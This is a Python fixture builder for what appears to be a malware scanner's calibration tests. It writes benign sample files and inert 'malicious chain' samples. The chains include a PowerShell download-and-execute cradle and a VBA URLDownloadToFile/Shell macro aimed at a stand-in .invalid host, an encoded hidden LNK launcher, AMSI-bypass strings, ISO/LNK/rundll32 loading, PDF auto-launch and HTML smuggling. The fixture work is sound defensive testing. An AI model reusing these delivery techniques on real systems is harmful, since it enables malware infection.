"""Score-calibration scenario set (analyst review, docs/review/ANALYST_REVIEW.md).

Writes two harmless, deterministic groups below ``--out``:

* ``benign/``  realistic clean files (expected: low score, few/no findings);
* ``chains/``  typical malicious delivery *structures* with inert markers
  (expected: high score). Payloads follow catalog 11.1: EICAR, minimal ``C3``
  PEs, ``.invalid`` hosts, RFC 5737 IPs, the non-existent
  ``malscope-test.invalid.exe``; dangerous VBA calls only in a never-called
  procedure.

Usage::

    python tests/fixtures/build_calibration.py --out DIR
    PYTHONPATH=src python -m malscope scan DIR --no-ai -q --json OUTDIR
"""

from __future__ import annotations

import argparse
import base64
import sys
from collections.abc import Callable
from pathlib import Path

if __package__ in (None, ""):
    sys.path.insert(0, str(Path(__file__).resolve().parents[2]))

from tests.fixtures.builders import iso, lnk, ole, ooxml, pdf, pe, rtf, text, zip

EICAR = zip.EICAR

# --------------------------------------------------------------------------- benign
README = (
    "Project Atlas - release notes\n=============================\n\n"
    "Version 6.1.7601.1 fixes the export dialog and updates the docs at\n"
    "https://www.python.org/downloads/ and https://learn.microsoft.com/en-us/windows/.\n"
    "Contact: support@example.com. Build server: build01.corp.example.\n"
    "Run setup.exe or msiexec /i atlas.msi to install. See C:\\Program Files\\Atlas\\.\n"
)

ADMIN_PS1 = r"""<#
.SYNOPSIS
  Weekly maintenance for file servers (IT Ops).
#>
[CmdletBinding()]
param(
    [string]$LogDir = "C:\Logs\Maint",
    [int]$Days = 30
)
Set-StrictMode -Version Latest
$ErrorActionPreference = 'Stop'
if (-not (Test-Path $LogDir)) { New-Item -ItemType Directory -Path $LogDir | Out-Null }
$services = Get-Service -Name 'W32Time','Spooler' | Select-Object Name, Status
$services | Export-Csv -Path (Join-Path $LogDir 'services.csv') -NoTypeInformation
Get-ChildItem -Path $LogDir -Filter *.log |
    Where-Object { $_.LastWriteTime -lt (Get-Date).AddDays(-$Days) } |
    Remove-Item -WhatIf
$events = Get-WinEvent -LogName System -MaxEvents 50 | Where-Object Level -le 2
Write-Host ("{0} errors in the last 50 system events" -f $events.Count)
$installer = Join-Path $env:TEMP 'agent.msi'
Invoke-WebRequest -Uri 'https://downloads.example.com/agent/agent-2.4.1.msi' -OutFile $installer
Start-Process -FilePath msiexec.exe -ArgumentList "/i `"$installer`" /qn" -Wait
Restart-Service -Name W32Time
"""

BENIGN_HTML = """<!DOCTYPE html>
<html lang="en"><head><meta charset="utf-8"><title>Contoso - Quarterly report</title>
<link rel="stylesheet" href="/static/site.css">
<script src="https://cdn.example.com/jquery-3.7.1.min.js"></script>
<script>
  window.dataLayer = window.dataLayer || [];
  function gtag(){dataLayer.push(arguments);}
  gtag('js', new Date());
  document.addEventListener('DOMContentLoaded', function () {
    var btn = document.getElementById('menu');
    if (btn) { btn.addEventListener('click', function () { document.body.classList.toggle('open'); }); }
  });
</script></head>
<body><header><button id="menu">Menu</button></header>
<form action="/search" method="get"><input type="text" name="q"><button>Search</button></form>
<p>Download the <a href="/files/q3-report.pdf">Q3 report (PDF)</a> or the
<a href="https://www.example.com/tools/setup.msi">desktop tool</a>.</p>
<footer>&copy; 2026 Contoso Ltd.</footer></body></html>
"""

BENIGN_BAT = """@echo off
setlocal
set LOG=%~dp0install.log
echo Installing Atlas client... > "%LOG%"
msiexec /i "%~dp0atlas.msi" /qn /l*v "%LOG%"
if errorlevel 1 goto :fail
copy /y "%~dp0atlas.ini" "%ProgramData%\\Atlas\\atlas.ini" >nul
echo Done.
goto :eof
:fail
echo Installation failed, see %LOG%
exit /b 1
"""

BENIGN_JS = (
    "/*! tiny-utils v1.2.0 | MIT */\n"
    "(function(g){'use strict';function debounce(f,w){var t;return function(){var a=arguments,"
    "c=this;clearTimeout(t);t=setTimeout(function(){f.apply(c,a)},w)}}"
    "function fmt(n){return n.toLocaleString('en-US')}"
    "g.tinyUtils={debounce:debounce,fmt:fmt,version:'1.2.0'}})(typeof window!=='undefined'?window:this);\n"
)

BENIGN_XLSM_VBA = (
    "Private Sub Workbook_Open()\n"
    '    Sheets("Summary").Range("A1").Value = "Updated " & Format(Now, "yyyy-mm-dd")\n'
    '    Sheets("Summary").Columns("A:D").AutoFit\n'
    "End Sub\n"
)


def benign_pe() -> bytes:
    return pe.make_min_pe(
        imports={
            "kernel32.dll": ["GetModuleHandleW", "ExitProcess", "GetCommandLineW", "CreateFileW"],
            "user32.dll": ["MessageBoxW", "CreateWindowExW"],
        },
        version_info={
            "CompanyName": "Contoso Ltd",
            "FileDescription": "Atlas helper",
            "OriginalFilename": "atlashelper.exe",
            "ProductName": "Atlas",
        },
        manifest=(
            '<assembly xmlns="urn:schemas-microsoft-com:asm.v1" manifestVersion="1.0">'
            '<trustInfo><security><requestedPrivileges><requestedExecutionLevel level="asInvoker"/>'
            "</requestedPrivileges></security></trustInfo></assembly>"
        ),
    )


def benign_rtf_with_picture() -> bytes:
    png = text.make_png() + text.deterministic_bytes(3000, seed=7)
    pict = "{\\pict\\pngblip\\picw64\\pich64 " + png.hex() + "}"
    return rtf.make_rtf(body="Quarterly summary attached as picture. " + pict)


def benign_zip() -> bytes:
    return zip.make_zip(
        [
            ("report/README.txt", README.encode()),
            ("report/q3.pdf", pdf.make_pdf(page_text="Q3 numbers")),
            ("report/logo.png", text.make_png()),
        ]
    )


# --------------------------------------------------------------------------- chains
MACRO_CHAIN = (
    "Sub Document_Open()\n"
    "    Dim u As String\n"
    '    u = "http://payload.example.invalid/x"\n'
    '    MsgBox "malscope-test"\n'
    "End Sub\n"
    "Private Sub NeverCalled()\n"
    '    URLDownloadToFile 0, "http://payload.example.invalid/x", "malscope-test.invalid.exe", 0, 0\n'
    '    Shell "malscope-test.invalid.exe", vbHide\n'
    "End Sub\n"
)
MACRO_DECL = (
    'Private Declare PtrSafe Function URLDownloadToFile Lib "urlmon" Alias '
    '"URLDownloadToFileA" (ByVal pCaller As Long, ByVal szURL As String, '
    "ByVal szFileName As String, ByVal dwReserved As Long, ByVal lpfnCB As Long) As Long\n"
)
LURE = "This document is protected. Enable Content to view the invoice."
PS_STAGE = "IEX (New-Object Net.WebClient).DownloadString('http://payload.example.invalid/x')"


def enc_args() -> str:
    return "-w hidden -nop -enc " + base64.b64encode(PS_STAGE.encode("utf-16-le")).decode()


def chain_lnk() -> bytes:
    return lnk.make_lnk(
        args=enc_args(),
        show_cmd=lnk.SW_SHOWMINNOACTIVE,
        icon="C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe",
        icon_index=11,
    )


def chain_iso() -> bytes:
    return iso.make_iso(
        [
            iso.IsoFileSpec(
                "DATA.DLL",
                pe.make_min_pe(dll=True, exports=[pe.ExportSpec("DllRegisterServer")]),
                hidden=True,
            ),
            (
                "INVOICE.LNK",
                lnk.make_lnk(
                    target="C:\\Windows\\System32\\rundll32.exe",
                    args="DATA.DLL,DllRegisterServer",
                    show_cmd=lnk.SW_SHOWMINNOACTIVE,
                    icon="C:\\Windows\\System32\\imageres.dll",
                    icon_index=2,
                ),
            ),
        ]
    )


def chain_pdf() -> bytes:
    return pdf.make_pdf(
        open_action_js="this.exportDataObject({cName: 'invoice.exe', nLaunch: 2});",
        embedded_files=[("invoice.exe", pe.make_min_pe())],
    )


def chain_rtf() -> bytes:
    native = b"\x1c\x00\x00\x00\x02\x00" + b"\x41" * 64
    return rtf.make_rtf(
        objects=[rtf.RtfObjectSpec("Equation.3", ole.make_equation_object() + native)]
    )


def scenarios() -> dict[str, Callable[[], bytes]]:
    """Name -> builder."""
    return {
        # benign
        "benign/release_notes.txt": lambda: README.encode(),
        "benign/q3_report.pdf": lambda: pdf.make_pdf(
            page_text="Q3 report", uris=["https://www.example.com/q3"]
        ),
        "benign/letter.docx": lambda: ooxml.make_ooxml(
            "docx",
            body_text="Dear customer, please find the contract attached.",
            core_props={"creator": "J. Doe", "lastModifiedBy": "J. Doe"},
            external_rels=[("word/document.xml", "hyperlink", "https://www.example.com/terms")],
        ),
        "benign/budget.xlsx": lambda: ooxml.make_ooxml("xlsx", hidden_sheets=["Lookup"]),
        "benign/atlashelper.exe": benign_pe,
        "benign/report_bundle.zip": benign_zip,
        "benign/index.html": lambda: BENIGN_HTML.encode(),
        "benign/maintenance.ps1": lambda: ADMIN_PS1.encode(),
        "benign/install.bat": lambda: BENIGN_BAT.encode(),
        "benign/tiny-utils.min.js": lambda: BENIGN_JS.encode(),
        "benign/summary_with_picture.rtf": benign_rtf_with_picture,
        "benign/word_shortcut.lnk": lambda: lnk.make_lnk(
            target="C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
            working_dir="C:\\Users\\Public\\Documents",
            tracker=None,
        ),
        "benign/team_macro.xlsm": lambda: ooxml.make_ooxml(
            "xlsm", vba_modules={"ThisWorkbook": BENIGN_XLSM_VBA}
        ),
        # chains
        "chains/invoice_macro.docm": lambda: ooxml.make_ooxml(
            "docm", body_text=LURE, vba_modules={"Module1": MACRO_DECL + MACRO_CHAIN}
        ),
        "chains/invoice_macro.doc": lambda: ole.make_ole_doc(
            vba_modules={"Module1": MACRO_DECL + MACRO_CHAIN}
        ),
        "chains/Invoice.pdf.lnk": chain_lnk,
        "chains/invoice_iso_loader.iso": chain_iso,
        "chains/invoice_smuggling.html": lambda: text.make_html_smuggling(
            zip.make_zip([("invoice.exe", pe.make_min_pe())])
        ),
        "chains/invoice_openaction.pdf": chain_pdf,
        "chains/invoice_equation.rtf": chain_rtf,
        "chains/invoice_double_ext.zip": lambda: zip.make_zip(
            [("Invoice.pdf.exe", pe.make_min_pe())]
        ),
        "chains/xlm_autoopen.xls": lambda: ole.make_ole_xls(
            [("Sheet1", 0, 0), ("Macro1", 1, 2)], auto_open=True
        ),
        "chains/stager.ps1": lambda: (
            "$k = @('AmsiUtils','amsiInitFailed')\n" + PS_STAGE + "\n"
        ).encode(),
    }


def main(argv: list[str] | None = None) -> int:
    """CLI entry point."""
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--out", type=Path, required=True)
    args = parser.parse_args(argv)
    for name, make in sorted(scenarios().items()):
        path = args.out / name
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_bytes(make())
    print(f"{len(scenarios())} scenarios written to {args.out}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
